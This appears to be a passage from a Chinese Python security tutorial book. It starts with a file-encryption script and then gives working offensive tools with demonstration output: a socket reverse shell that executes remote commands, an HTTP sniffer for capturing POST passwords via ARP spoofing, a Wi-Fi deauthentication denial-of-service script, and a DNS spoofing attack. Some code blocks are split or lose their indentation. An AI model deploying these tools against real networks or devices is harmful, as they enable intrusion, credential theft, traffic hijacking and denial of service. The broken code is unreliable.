太棒了！让我们使用 `argparse`，这样我们就可以从命令行传递参数：

```
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="File Encryptor Script with a Password")
    parser.add_argument("file", help="File to encrypt/decrypt")
    parser.add_argument("-s", "--salt-size", help="If this is set, a new salt with the passed size is generated",
                        type=int)
    parser.add_argument("-e", "--encrypt", action="store_true",
                        help="Whether to encrypt the file, only -e or -d can be specified.")
    parser.add_argument("-d", "--decrypt", action="store_true",
                        help="Whether to decrypt the file, only -e or -d can be specified.")

    args = parser.parse_args()
    file = args.file

    if args.encrypt:
        password = getpass.getpass("Enter the password for encryption: ")
    elif args.decrypt:
        password = getpass.getpass("Enter the password you used for encryption: ")

    if args.salt_size:
        key = generate_key(password, salt_size=args.salt_size, save_salt=True)
    else:
        key = generate_key(password, load_existing_salt=True)

    encrypt_ = args.encrypt
    decrypt_ = args.decrypt

    if encrypt_ and decrypt_:
        raise TypeError("Please specify whether you want to encrypt the file or decrypt it.")
    elif encrypt_:
        encrypt(file, key)
    elif decrypt_:
        decrypt(file, key)
    else:
        raise TypeError("Please specify whether you want to encrypt the file or decrypt it.")
```

让我们通过加密 `data.csv` 来测试我们的脚本，就像之前一样：

```
$ python crypt_password.py data.csv --encrypt --salt-size 16
Enter the password for encryption:
```

系统会提示你输入密码，`get_pass()` 会隐藏你输入的字符，因此更安全。你还会注意到 `salt.salt` 文件已生成。

如果你打开目标 `data.csv` 文件，你会看到它已被加密。现在让我们尝试用错误的密码解密它：

```
$ python crypt_password.py data.csv --decrypt
Enter the password you used for encryption:
Invalid token, most likely the password is incorrect
```

`data.csv` 保持原样。让我们输入加密时使用的正确密码：

```
$ python crypt_password.py data.csv --decrypt
Enter the password you used for encryption:
File decrypted successfully
```

太神奇了！你会看到 `data.csv` 恢复到了原始形式。

请注意，如果你在解密时生成了另一个盐值（通过传递 `-s` 或 `--salt-size`），即使密码正确，你也无法恢复文件，因为新的盐值会覆盖之前的盐值，因此请确保在解密时不要传递 `-s` 或 `--salt-size`。

## 结论

查看[密码学官方文档](https://cryptography.io/en/latest/)获取更多详细信息和说明。

请注意，你需要小心处理大文件，因为文件需要完全加载到内存中才能进行加密。对于大文件，你需要考虑使用一些数据分割方法或[文件压缩](https://docs.python.org/3/library/gzip.html)！

这里是本教程中使用的两种技术的[完整代码](https://github.com/your-repo)。

另外，如果你对密码学感兴趣，我个人建议你在 Coursera 上学习 [Cryptography I](https://www.coursera.org/learn/crypto) 课程，因为它内容详细，非常适合你作为程序员学习。

## 项目 21：在 Python 中创建反向 Shell

使用套接字在 Python 中构建一个反向 Shell，它可以执行远程 Shell 命令并将结果发送回服务器。

## 介绍

有许多方法可以控制一个被入侵的系统。一种常见的做法是获得交互式 Shell 访问权限，这使你能够尝试完全控制操作系统。然而，大多数基本防火墙会阻止直接远程连接。绕过这一点的方法之一是使用反向 Shell。

反向 Shell 是一个执行本地 cmd.exe（对于 Windows）或 bash/zsh（对于类 Unix 系统）命令并将输出发送到远程机器的程序。使用反向 Shell，目标机器会主动连接到攻击者的机器，而攻击者的机器在指定端口监听传入连接；这将绕过防火墙。

我们将实现的代码的基本思想是，攻击者的机器将持续监听连接。一旦客户端（或目标机器）连接，服务器将向目标机器发送 Shell 命令并期望输出结果。

**相关：** [如何在 Python 中使用 hashlib 实现哈希算法](https://realpython.com)。

## 服务器端

首先，让我们从服务器端（攻击者的代码）开始：

```
import socket

SERVER_HOST = "0.0.0.0"
SERVER_PORT = 5003
BUFFER_SIZE = 1024 * 128 # 128KB max size of messages, feel free to increase
# separator string for sending 2 messages in one go
SEPARATOR = "<sep>"
# create a socket object
s = socket.socket()
```

注意我使用了 `0.0.0.0` 作为服务器 IP 地址，这意味着本地机器上的所有 IPv4 地址。你可能会想，为什么我们不直接使用本地 IP 地址或 `localhost` 或 `127.0.0.1`？嗯，如果服务器有两个 IP 地址，比如一个网络上的 `192.168.1.101`，另一个网络上的 `10.0.1.1`，并且服务器监听 `0.0.0.0`，那么它将可以通过这两个 IP 地址访问。

然后我们指定了一些变量并初始化了 TCP 套接字。注意我使用了 `5003` 作为 TCP 端口，你可以选择任何高于 1024 的端口；只需确保它未被使用，并且你应该在两端（即服务器和客户端）使用相同的端口。

然而，恶意的反向 Shell 通常使用流行的端口 80（即 `HTTP`）或 443（即 `HTTPS`），这将允许它绕过目标客户端的防火墙限制，你可以随意更改并尝试！

现在让我们将刚刚创建的套接字绑定到我们的 IP 地址和端口：

```
# bind the socket to all IP addresses of this host
s.bind((SERVER_HOST, SERVER_PORT))
```

监听连接：

```
s.listen(5)
print(f"Listening as {SERVER_HOST}:{SERVER_PORT} ...")
```

如果有任何客户端尝试连接到服务器，我们需要接受它：

```
# accept any connections attempted
client_socket, client_address = s.accept()
print(f"{client_address[0]}:{client_address[1]} Connected!")
```

`accept()` 函数等待传入连接并返回一个表示连接的新套接字（`client_socket`），以及连接的地址（IP 和端口）。

客户端。

现在，以下代码仅在用户连接到服务器时执行；让我们接收来自客户端的消息，其中包含客户端的当前工作目录：

```
# 接收客户端的当前工作目录
cwd = client_socket.recv(BUFFER_SIZE).decode()
print("[+] 当前工作目录:", cwd)
```

请注意，我们需要在发送前将消息编码为字节，并且必须使用 `client_socket` 而不是服务器套接字来发送消息。

现在让我们开始主循环，该循环用于发送 shell 命令、检索结果并打印它们：

```
while True:
    # 从提示符获取命令
    command = input(f"{cwd} $> ")
    if not command.strip():
        # 空命令
        continue
    # 将命令发送给客户端
    client_socket.send(command.encode())
    if command.lower() == "exit":
        # 如果命令是 exit，则直接跳出循环
        break
    # 检索命令结果
    output = client_socket.recv(BUFFER_SIZE).decode()
    # 分割命令输出和当前目录
    results, cwd = output.split(SEPARATOR)
```

```
# 打印输出
print(results)
```

在上面的代码中，我们提示服务器用户（即攻击者）输入他想在客户端执行的命令；我们将该命令发送给客户端，并期望将命令的输出打印到控制台。

请注意，我们将输出分割为命令结果和当前工作目录。这是因为客户端将在单次发送操作中同时发送这两条消息。

如果命令是 "exit"，则直接退出循环并关闭连接。

## 客户端

现在让我们看看客户端的代码，打开一个新文件并编写：

```
import socket
import os
import subprocess
import sys

SERVER_HOST = sys.argv[1]
SERVER_PORT = 5003
BUFFER_SIZE = 1024 * 128 # 消息最大大小为 128KB，可随意增大
# 用于一次发送两条消息的分隔符字符串
SEPARATOR = "<sep>"
```

上面，我们将 `SERVER_HOST` 设置为从命令行参数传递的值，这是服务器机器的 IP 或主机名。如果你在本地网络中，那么你应该通过在 Windows 上使用 `ipconfig` 命令或在 Linux 上使用 `ifconfig` 命令来获取服务器的私有 IP。

请注意，如果你在同一台机器上测试这两个代码，你可以将 `SERVER_HOST` 设置为 `127.0.0.1`，它将正常工作。

让我们创建套接字并连接到服务器：

```
# 创建套接字对象
s = socket.socket()
# 连接到服务器
s.connect((SERVER_HOST, SERVER_PORT))
```

记住，服务器期望在连接后立即接收客户端的当前工作目录。让我们发送它：

```
# 获取当前目录
cwd = os.getcwd()
s.send(cwd.encode())
```

我们使用了 `os` 模块中的 `getcwd()` 函数，该函数返回当前工作目录。例如，如果你在桌面执行此代码，它将返回桌面的绝对路径。

进入主循环，我们首先从服务器接收命令，执行它，然后将结果发回。以下是相关代码：

```
while True:
    # 从服务器接收命令
    command = s.recv(BUFFER_SIZE).decode()
    splited_command = command.split()
    if command.lower() == "exit":
```

```
# 如果命令是 exit，则直接跳出循环
break
if splited_command[0].lower() == "cd":
    # cd 命令，更改目录
    try:
        os.chdir(' '.join(splited_command[1:]))
    except FileNotFoundError as e:
        # 如果出错，将错误信息作为输出
        output = str(e)
    else:
        # 如果操作成功，输出为空消息
        output = ""
else:
    # 执行命令并检索结果
    output = subprocess.getoutput(command)
# 获取当前工作目录作为输出
cwd = os.getcwd()
# 将结果发回服务器
message = f"{output}{SEPARATOR}{cwd}"
s.send(message.encode())
# 关闭客户端连接
s.close()
```

首先，我们使用套接字对象上的 `recv()` 方法从服务器接收命令，然后检查它是否是 `cd` 命令，如果是，则使用 `os.chdir()` 函数更改目录，这是因为 `subprocess.getoutput()` 会生成自己的进程，不会更改当前 Python 进程的目录。

之后，如果不是 `cd` 命令，那么我们只需使用 `subprocess.getoutput()` 函数来获取执行命令的输出。

最后，我们准备包含命令输出和工作目录的消息，然后发送它。

## 结果

好的，我们已经完成了双方代码的编写。让我们运行它们。首先，你需要运行服务器来监听该端口，然后运行客户端。

以下是我启动服务器并建立新的客户端连接，然后运行演示 `dir` 命令时的截图：

![](img/ce56e3401d1cf59e9d69052094d3d98b_174_0.png)

这是我在客户端运行的命令：

![](img/ce56e3401d1cf59e9d69052094d3d98b_174_1.png)

不可思议，对吧？你可以执行该操作系统中可用的任何 shell 命令。

请注意，我使用了 `127.0.0.1` 在同一台机器上运行双方，但你也可以在本地网络或互联网上远程执行。

## 结论

以下是一些扩展该代码的思路：

- 使用内置的 `threading` 模块，使服务器能够同时接受多个客户端连接。
- 添加一个自定义命令，使用 psutil 第三方模块获取系统和硬件信息。查看此教程：[如何在 Python 中获取硬件和系统信息](https://realpython.com/getting-hardware-system-information-python/)。
- 添加下载和上传命令，以便从客户端下载文件和向客户端上传文件。查看此内容：[如何在 Python 中使用套接字在网络中传输文件](https://realpython.com/python-sockets/)。
- 制作一个自定义命令来录制客户端的屏幕，然后下载录制的视频。此教程可以提供帮助：[如何在 Python 中制作屏幕录制器](https://realpython.com/screen-recorder-python/)。
- 添加另一个命令来录制客户端默认麦克风的音频。查看[此教程](https://realpython.com/python-speech-recognition/)。
- 还有更多！可能性是无限的。这里唯一的限制是你的想象力！

此外，Linux 中有一个名为 `netcat` 的实用程序，你可以用它来构建反向 shell。查看[此教程](https://www.hackingarticles.com/reverse-shell-with-netcat/)，它可以帮助你[在 Linux 中设置反向 shell](https://www.hackingarticles.com/reverse-shell-with-netcat/)。

总之，反向 shell 通常并非恶意代码。我们可以将其用于合法目的；例如，你可以使用它来远程管理你的机器。

# 项目 22：在 Python 中使用 Scapy 嗅探网络中的 HTTP 数据包

嗅探并打印 HTTP 数据包信息，例如 URL 和原始数据（密码、搜索查询等），前提是方法为 POST。

监控网络对于网络安全工程师来说似乎总是一项有用的任务，因为它使他们能够了解网络中发生的情况，查看和控制恶意流量等。在本教程中，你将了解如何在 Python 中使用 Scapy 嗅探网络中的 HTTP 数据包。

还有其他工具可以捕获流量，例如 tcpdump 或 Wireshark，但在本指南中，我们将使用 Python 中的 Scapy 库来嗅探数据包。

我们将在本教程中看到的这个方法背后的基本思想是，我们持续嗅探数据包，一旦捕获到 **HTTP 请求**，我们就从数据包中提取一些信息并打印出来，很简单吧？让我们开始吧。

在 Scapy 2.4.3+ 中，默认支持 HTTP 数据包。让我们安装本教程所需的依赖项：

```
pip3 install scapy colorama
```

如果你在安装 Scapy 时遇到问题，请查看这些教程：

- [如何在 Windows 上安装 Scapy](https://www.google.com/search?q=How+to+Install+Scapy+on+Windows)
- [如何在 Ubuntu 上安装 Scapy](https://www.google.com/search?q=How+to+Install+Scapy+on+Ubuntu)

我们这里需要 colorama 只是为了在终端中[更改文本颜色](https://www.google.com/search?q=changing+text+color)。

让我们导入必要的模块：from scapy.all import *
from scapy.layers.http import HTTPRequest # 导入HTTP数据包
from colorama import init, Fore
# 初始化colorama
init()
# 定义颜色
GREEN = Fore.GREEN
RED   = Fore.RED
RESET = Fore.RESET

让我们定义处理嗅探的函数：

```python
def sniff_packets(iface=None):
    """
    使用`iface`嗅探80端口的数据包，如果为None（默认值），则使用Scapy的默认接口
    """
    if iface:
        # 80端口用于http（通常）
        # `process_packet`是回调函数
        sniff(filter="port 80", prn=process_packet, iface=iface, store=False)
    else:
        # 使用默认接口嗅探
        sniff(filter="port 80", prn=process_packet, store=False)
```

你可能注意到，我们在这里指定了端口80，这是因为**HTTP**的标准端口是80，所以我们已经过滤掉了不需要的数据包。

我们将`process_packet()`函数作为回调函数传递给`sniff()`函数，每当嗅探到一个数据包时就会调用它，它以数据包作为参数，让我们来实现它：

```python
def process_packet(packet):
    """
    每当嗅探到一个数据包时执行此函数
    """
    if packet.haslayer(HTTPRequest):
        # 如果这个数据包是一个HTTP请求
        # 获取请求的URL
        url = packet[HTTPRequest].Host.decode() + packet[HTTPRequest].Path.decode()
        # 获取请求者的IP地址
        ip = packet[IP].src
        # 获取请求方法
        method = packet[HTTPRequest].Method.decode()
        print(f"\n{GREEN}[+] {ip} 使用 {method} 请求了 {url}{RESET}")
        if show_raw and packet.haslayer(Raw) and method == "POST":
            # 如果show_raw标志启用，有原始数据，并且请求方法是"POST"
            # 则显示原始数据
            print(f"\n{RED}[*] 一些有用的原始数据: {packet[Raw].load}{RESET}")
```

我们在这里提取了请求的URL、请求者的IP和请求方法，但不要局限于此，尝试使用`packet.show()`方法打印整个HTTP请求数据包，你会看到那里可以提取大量信息。

不用担心`show_raw`变量，它只是一个全局标志，指示我们是否打印POST原始数据，例如密码、搜索查询等。我们将在脚本的参数中传递它。

现在让我们实现主代码：

```python
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="HTTP数据包嗅探器，当你处于中间人位置时很有用。" \
                                    + "建议你在使用此脚本之前运行ARP欺骗，否则它会嗅探你自己的数据包")
    parser.add_argument("-i", "--iface", help="要使用的接口，默认是scapy的默认接口")
    parser.add_argument("--show-raw", dest="show_raw",
                        action="store_true", help="是否打印POST原始数据，例如密码、搜索查询等。")
    # 解析参数
    args = parser.parse_args()
    iface = args.iface
    show_raw = args.show_raw
    sniff_packets(iface)
```

我们使用了`argparse`模块来解析来自命令行或终端的参数，现在让我们运行脚本（我将其命名为**http_filter.py**）：

```
root@rockikz:~/pythonscripts# python3 http_sniffer.py -i wlan0 --show-raw
```

以下是在我的本地机器上浏览HTTP网站后的输出：

```
[+] 192.168.1.105 使用 GET 请求了 www.startimes.com/_Incapsula_Resource?&WMKMTSR=1&e=0.2694467888188332
[+] 192.168.1.105 使用 POST 请求了 webtv.um.org/live/
[*] 一些有用的原始数据: b'-----------------------------656442702997629478019037\r\nContent-Disposition: form-data; name="test"\r\n\r\ntest\r\n-----------------------------656442702997629478019037--\r\n'
[+] 192.168.1.105 使用 GET 请求了 www.myenglishlab.com/
[+] 192.168.1.105 使用 GET 请求了 th3professional.com/
[+] 192.168.1.105 使用 GET 请求了 www.th3professional.com/
[+] 192.168.1.105 使用 GET 请求了 pagead2.googlesyndication.com/pagead/show_ads.js
[+] 192.168.1.105 使用 GET 请求了 pagead2.googlesyndication.com/pagead/js/adsbygoogle.js
```

你现在可能想知道在我的本地计算机上嗅探HTTP数据包有什么好处。嗯，当你处于中间人位置时，你可以嗅探整个网络或特定主机的数据包。

为此，你需要使用此脚本对目标进行ARP欺骗，以下是使用方法：

```
root@rockikz:~# python3 arp_spoof.py 192.168.1.100 192.168.1.1 --verbose
[!] 启用IP路由...
[+] IP路由已启用。
[+] 发送给 192.168.1.100 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] 发送给 192.168.1.1 : 192.168.1.100 is-at 64:70:02:07:40:50
[+] 发送给 192.168.1.100 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] 发送给 192.168.1.1 : 192.168.1.100 is-at 64:70:02:07:40:50
[+] 发送给 192.168.1.100 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] 发送给 192.168.1.1 : 192.168.1.100 is-at 64:70:02:07:40:50
[+] 发送给 192.168.1.100 : 192.168.1.1 is-at 64:70:02:07:40:50
```

此时，我们正在欺骗"192.168.1.100"，让它认为我们是路由器，因此任何发送到该目标机器或从该目标机器发出的数据包都会先流向我们，然后再流向路由器。更多信息，请查看此教程。

现在让我们再次尝试运行**http_filter.py**脚本：

```
root@rockikz:~/pythonscripts# python3 http_sniffer.py -i wlan0 --show-raw
```

在"192.168.1.100"（我的Windows机器）上浏览互联网后，我得到了这个输出（在我的攻击机器上）：

```
[+] 192.168.1.100 使用 GET 请求了 google.com/
[+] 192.168.1.100 使用 GET 请求了 www.google.com/
[+] 192.168.1.100 使用 GET 请求了 www.bbc.com/
[+] 192.168.1.100 使用 GET 请求了 www.bbc.com/contact
```

很酷，对吧？注意，你还可以使用[sslstrip](https://github.com/moxie0/sslstrip)来扩展此功能，以便也能嗅探HTTPS请求！

> **免责声明：** *请在你有权限的网络上使用此工具，作者不对你对未授权网络造成的任何损害负责。*

好了，这就是如何嗅探网络中数据包的快速演示，不过这是一个示例，你可以随意修改代码，进行实验！

此外，还有可能修改这些数据包并将[Javascript注入HTTP响应](https://github.com/securitytube/python-pcap-courses/blob/master/pcap-inject/inject.py)，请查看[此教程](https://github.com/securitytube/python-pcap-courses/blob/master/pcap-inject/inject.py)。

## 项目23：使用Python中的Scapy断开设备与Wi-Fi的连接

通过使用Python中的Scapy库持续发送去认证帧来强制设备断开网络连接，这被称为去认证攻击。

在本教程中，我们将看到如何使用Scapy在Python中将设备踢出你实际上不属于的特定网络，这可以通过使用处于监控模式的网络设备在空中发送[去认证帧](https://github.com/securitytube/python-pcap-courses/blob/master/scapy-deauth/deauth.py)来实现。

攻击者可以随时向无线接入点发送带有受害者伪造MAC地址的去认证帧，导致接入点与该用户解除认证。正如你可能猜测的那样，该协议不需要对此帧进行任何加密，攻击者只需要知道受害者的MAC地址，这很容易使用像[airodump-ng](https://www.aircrack-ng.org/doku.php?id=airodump-ng)这样的工具捕获。

让我们导入Scapy（你需要先安装它，请访问此[教程](https://scapy.readthedocs.io/en/latest/installation.html)或[官方Scapy文档](https://scapy.readthedocs.io/en/latest/)进行安装）：

```python
from scapy.all import *
```

幸运的是，[Scapy](https://scapy.readthedocs.io/en/latest/)有一个数据包类Dot11Deauth()，它完全符合我们的需求，它接受一个[802.11原因代码](https://supportforums.cisco.com/document/11880680/802-11-reason-codes)作为参数，我们现在选择值为7（如[此处](https://www.oreilly.com/library/view/80211-wireless-networks/0596100523/ch04.html)所述，这是从非关联站点接收到的帧）。

让我们构造数据包：

```python
target_mac = "00:ae:fa:81:e2:5e"
gateway_mac = "e8:94:f6:c4:97:3f"
# 802.11帧
# addr1: 目标MAC
# addr2: 源MAC
# addr3: 接入点MAC
dot11 = Dot11(addr1=target_mac, addr2=gateway_mac,
              addr3=gateway_mac)
# 将它们堆叠起来
packet = RadioTap()/dot11/Dot11Deauth(reason=7)
# 发送数据包
sendp(packet, inter=0.1, count=100, iface="wlan0mon", verbose=1)
```

这基本上是接入点向目标请求解除认证，这就是为什么我们将目标MAC地址设置为目标设备的MAC地址，将源MAC地址设置为接入点的MAC地址，然后我们以每0.1秒100次的频率发送堆叠帧，这将导致10秒的解除认证。

你也可以将"ff:ff:ff:ff:ff:ff"（广播MAC地址）设置为addr1（target_mac），这将导致完全拒绝服务，因为没有设备可以连接到该接入点。这相当有害！

现在要运行这个，你需要一台Linux机器和一个处于监听模式的网络接口。要启用网络接口的监听模式，你可以使用iwconfig或airmon-ng（安装[aircrack-ng](https://www.aircrack-ng.org/)后）Linux工具：

```
sudo ifconfig wlan0 down
sudo iwconfig wlan0 mode monitor
```

或者：

```
sudo airmon-ng start wlan0
```

我的网络接口名为wlan0，但你应该使用你自己的正确网络接口名称。

现在你可能想知道，如果我们没有连接到该网络，我们如何获取网关和目标MAC地址？这是一个好问题，当你将网卡设置为监听模式时，你实际上可以使用Linux中的这个命令（安装[aircrack-ng](https://www.aircrack-ng.org/)后）嗅探空中的数据包：

```
airodump-ng wlan0mon
```

**注意：** *wlan0mon是我在监听模式下的网络接口名称，你可以使用iwconfig Linux工具检查你的网络接口名称。*

此命令将持续嗅探[802.11信标帧](https://example.com)，并将Wi-Fi网络以及附近连接到它的设备排列给你。

在我们执行脚本之前，我的受害者的Android手机（MAC地址为"00:ae:fa:81:e2:5e"）正常连接到Wi-Fi接入点（MAC地址为"e8:94:f6:c4:97:3f"）：

![](img/ce56e3401d1cf59e9d69052094d3d98b_184_0.png)

现在让我们执行脚本：

```
root@rockikz:~/pythonscripts# python3 scapy_deauth.py -c 100 00:ae:fa:81:e2:5e e8:94:f6:c4:97:3f -i wlan0mon -v
[+] Sending 100 frames every 0.1s...
........................................
Sent 100 packets.
```

回到受害设备：

![](img/ce56e3401d1cf59e9d69052094d3d98b_184_1.png)

如你所见，我们成功进行了拒绝服务攻击！你可以传递`-c 0`（默认）来阻止他连接，直到你停止执行！

我强烈建议你查看[使用命令行参数的完整版本代码](https://example.com)，如图所示。

你可能想知道，这为什么有用？嗯，让我们看看：

- 拒绝服务攻击的主要目的之一是迫使客户端连接到[邪恶双接入点](https://en.wikipedia.org/wiki/Evil_twin_(wireless_networks))，该接入点可用于捕获客户端和流氓接入点之间传输的网络数据包。
- 它也可用于捕获WPA四次握手，然后攻击者需要破解WPA密码。
- 你也可以和朋友开玩笑！

**相关：** [如何使用Scapy在Python中创建虚假接入点](https://www.thepacketgeek.com/scapy/building-network-tools/part-10-fake-access-points/)。

最后，像往常一样，不要在没有权限的网络上使用这个，我们不承担任何责任，本教程仅供教育目的！

## 项目24：使用Scapy在Python中进行DNS欺骗攻击

使用Scapy库在Python中编写DNS欺骗脚本，以成功更改同一网络中目标机器的DNS缓存。

在[之前的教程](https://www.thepacketgeek.com/scapy/building-network-tools/part-8-arp-spoof/)中，我们讨论了ARP欺骗以及如何使用Scapy库成功进行此类攻击。然而，我们没有提到成为中间人的好处。在本教程中，我们将看到一个有趣的方法，DNS欺骗。

## 什么是DNS

**域名系统**服务器将人类可读的域名（如google.com）转换为用于建立服务器和客户端之间连接的IP地址，例如，如果用户想要连接到google.com，用户的机器将自动向DNS服务器发送请求，说“我想要google.com的IP地址”，如图所示：

![](img/ce56e3401d1cf59e9d69052094d3d98b_186_0.png)

服务器将响应相应的域名IP地址：

![](img/ce56e3401d1cf59e9d69052094d3d98b_187_0.png)

然后用户将正常连接到服务器：

![](img/ce56e3401d1cf59e9d69052094d3d98b_188_0.png)

好的，这完全正常，但现在如果用户和互联网之间有一台中间人机器呢？嗯，那台中间人可以是DNS欺骗者！

## 什么是DNS欺骗

**DNS欺骗**，也称为**DNS缓存中毒**，是一种计算机安全[黑客](https://en.wikipedia.org/wiki/Hacking)形式，其中损坏的[域名系统](https://en.wikipedia.org/wiki/Domain_Name_System)数据被引入[DNS解析器](https://en.wikipedia.org/wiki/DNS_resolver)的[缓存](https://en.wikipedia.org/wiki/Cache_(computing))，导致[名称服务器](https://en.wikipedia.org/wiki/Name_server)返回不正确结果记录，例如[IP地址](https://en.wikipedia.org/wiki/IP_address)。这导致[流量被重定向](https://en.wikipedia.org/wiki/Traffic_diversion)到攻击者的计算机（或任何其他计算机）。（[维基百科](https://en.wikipedia.org/wiki/DNS_spoofing)）

但我们将使用的方法有点不同，让我们看看实际操作：

![](img/ce56e3401d1cf59e9d69052094d3d98b_189_0.png)

注意：为了成为中间人，你需要执行[ARP欺骗脚本](ARP spoof script)，这样受害者将首先向你的机器发送DNS请求，而不是直接路由到互联网。

现在既然攻击者在中间，他会收到那个DNS请求，指示“google.com的IP地址是什么”，然后他会将其转发给DNS服务器，如下图所示：

![](img/ce56e3401d1cf59e9d69052094d3d98b_190_0.png)

DNS服务器收到一个合法请求，它将响应DNS响应：

![](img/ce56e3401d1cf59e9d69052094d3d98b_191_0.png)

攻击者现在收到了包含google.com真实IP地址的DNS响应，他现在要做的是将这个IP地址更改为恶意的假IP（在这种情况下，是他自己的Web服务器192.168.1.100或192.168.1.106或其他）：

![](img/ce56e3401d1cf59e9d69052094d3d98b_192_0.png)

这样，当用户在浏览器中输入google.com时，他会看到攻击者的假页面而没有察觉！

让我们看看如何使用Python中的[Scapy](https://scapy.net/)实现这种攻击。

## 编写脚本

首先，我需要提到我们将使用[NetfilterQueue库](https://github.com/kti/python-netfilterqueue)，它提供对Linux中由[iptables](https://www.netfilter.org/)规则匹配的数据包的访问（因此这只能在Linux发行版上工作）。

正如你可能猜测的那样，我们需要插入一个iptables规则，打开Linux终端并输入：

```
iptables -I FORWARD -j NFQUEUE --queue-num 0
```

此规则表示每当数据包被转发时，将其重定向（-j表示跳转）到netfilter队列号0。这将使我们能够将所有转发的数据包重定向到Python中。

现在，让我们安装所需的依赖项：

```
pip3 install netfilterqueue scapy
```

让我们导入模块（你需要先安装Scapy，请访问此[教程](tutorial)或[官方scapy文档](the official scapy documentation)进行安装）：

```
from scapy.all import *
from netfilterqueue import NetfilterQueue
import os
```

让我们定义DNS字典：

```
# DNS映射记录，随意添加/修改此字典
# 例如，google.com将被重定向到192.168.1.100
dns_hosts = {
    b"www.google.com.": "192.168.1.100",
    b"google.com.": "192.168.1.100",
    b"facebook.com.": "172.217.19.142"
}
```

netfilter队列对象需要一个回调函数，每当数据包被转发时调用，让我们实现它：

```
def process_packet(packet):
    """
```

每当一个新的数据包被重定向到 netfilter 队列时，这个回调函数就会被调用。
"""
# 将 netfilter 队列数据包转换为 scapy 数据包
scapy_packet = IP(packet.get_payload())
if scapy_packet.haslayer(DNSRR):
    # 如果数据包是 DNS 资源记录（DNS 应答）
    # 修改数据包
    print("[Before]:", scapy_packet.summary())
    try:
        scapy_packet = modify_packet(scapy_packet)
    except IndexError:
        # 不是 UDP 数据包，这可能是 IPerror/UDPerror 数据包
        pass
    print("[After ]:", scapy_packet.summary())
    # 重新设置为 netfilter 队列数据包
    packet.set_payload(bytes(scapy_packet))
# 接受数据包
packet.accept()
```

我们在这里所做的就是将 netfilter 队列数据包转换为 scapy 数据包，然后检查它是否是 DNS 响应。如果是，我们需要使用 `modify_packet(packet)` 函数来修改它。让我们定义这个函数：

```
def modify_packet(packet):
    """
    修改 DNS 资源记录 `packet`（应答部分），
    以映射我们全局定义的 `dns_hosts` 字典。
    例如，每当我们看到 google.com 的应答时，此函数会将
    真实的 IP 地址 (172.217.19.142) 替换为伪造的 IP 地址 (192.168.1.100)
    """
    # 获取 DNS 问题名称，即域名
    qname = packet[DNSQR].qname
    if qname not in dns_hosts:
        # 如果网站不在我们的记录中
        # 我们不想修改它
        print("no modification:", qname)
        return packet
    # 构造新的应答，覆盖原始应答
    # 设置 rdata 为我们想要重定向（欺骗）的 IP
    # 例如，google.com 将被映射到 "192.168.1.100"
    packet[DNS].an = DNSRR(rrname=qname, rdata=dns_hosts[qname])
    # 设置应答计数为 1
    packet[DNS].ancount = 1
    # 删除数据包的校验和和长度，因为我们已经修改了数据包
    # 需要重新计算（scapy 会自动完成）
    del packet[IP].len
    del packet[IP].chksum
    del packet[UDP].len
    del packet[UDP].chksum
    # 返回修改后的数据包
    return packet
```

现在，让我们在插入 iptables 规则后实例化 netfilter 队列对象：

```
QUEUE_NUM = 0
# 插入 iptables FORWARD 规则
os.system("iptables -I FORWARD -j NFQUEUE --queue-num " + str(QUEUE_NUM))
queue = NetfilterQueue()
```

我们需要将 netfilter 队列编号与我们刚刚编写的回调函数绑定并启动它：

```
try:
    # 将队列编号绑定到我们的回调函数 `process_packet`
    # 并启动它
    queue.bind(QUEUE_NUM, process_packet)
    queue.run()
except KeyboardInterrupt:
    # 如果想要退出，确保我们
    # 删除刚刚插入的规则，恢复正常。
    os.system("iptables --flush")
```

我将其包装在 try-except 中，以便在按下 CTRL+C 时检测到，这样我们就可以删除刚刚插入的 iptables 规则。

就是这样，现在在我们执行它之前，记住我们需要成为中间人，所以让我们执行我们在上一个教程中制作的 [ARP 欺骗脚本](arp spoof script)：

```
root@rockikz:~# python3 arp_spoof.py 192.168.1.105 192.168.1.1 --verbose
[!] Enabling IP Routing...
[+] IP Routing Enabled.
[+] Sent to 192.168.1.105 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.105 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.105 : 192.168.1.1 is-at 64:70:02:07:40:50
[+] Sent to 192.168.1.1 : 192.168.1.105 is-at 64:70:02:07:40:50
```

让我们执行我们刚刚创建的 DNS 欺骗器：

```
root@rockikz:~# python3 dns_spoof.py
```

现在脚本正在监听 DNS 响应，让我们转到受害机器并 ping google.com：

```
C:\Users\STRIX>ping google.com

Pinging google.com [192.168.1.100] with 32 bytes of data:
Reply from 192.168.1.100: bytes=32 time=1ms TTL=64
Reply from 192.168.1.100: bytes=32 time=1ms TTL=64
Reply from 192.168.1.100: bytes=32 time=1ms TTL=64
Reply from 192.168.1.100: bytes=32 time=2ms TTL=64

Ping statistics for 192.168.1.100:
    Packets: Sent = 4, Received = 4, Lost = 0 (0% loss),
Approximate round trip times in milli-seconds:
    Minimum = 1ms, Maximum = 2ms, Average = 1ms
```

等等，什么？google.com 的 IP 地址是 192.168.1.100！

让我们尝试浏览 google：

![](img/ce56e3401d1cf59e9d69052094d3d98b_197_0.png)

我在 192.168.1.100（一个本地服务器）上设置了一个简单的 Web 服务器，它返回了这个页面。现在 google.com 被映射到 192.168.1.100！这太神奇了。

回到攻击者的机器：

```
[Before]: IP / UDP / DNS Ans "172.217.19.142"
[After ]: IP / UDP / DNS Ans "b'192.168.1.100'"
[Before]: IP / UDP / DNS Ans "172.217.171.228"
[After ]: IP / UDP / DNS Ans "b'192.168.1.100'"
[Before]: IP / UDP / DNS Ans "157.240.195.35"
[After ]: IP / UDP / DNS Ans "b'172.217.19.142'"
```

恭喜！你已经成功完成了一个并不简单的 DNS 欺骗攻击脚本的编写。如果你想结束攻击，只需在 ARP 欺骗器和 DNS 欺骗器上按 CTRL+C 即可。

> **免责声明**：*对于在未获得许可的网络中使用此脚本，我概不负责，使用风险自负。*

总而言之，这种方法在网络渗透测试人员中广泛使用，现在你应该意识到这类攻击了。

## 如何在 Python 中使用 Scapy 创建伪造的接入点

使用 Python 中的 scapy 通过向空中发送有效的信标帧来创建伪造的接入点并欺骗附近的设备。

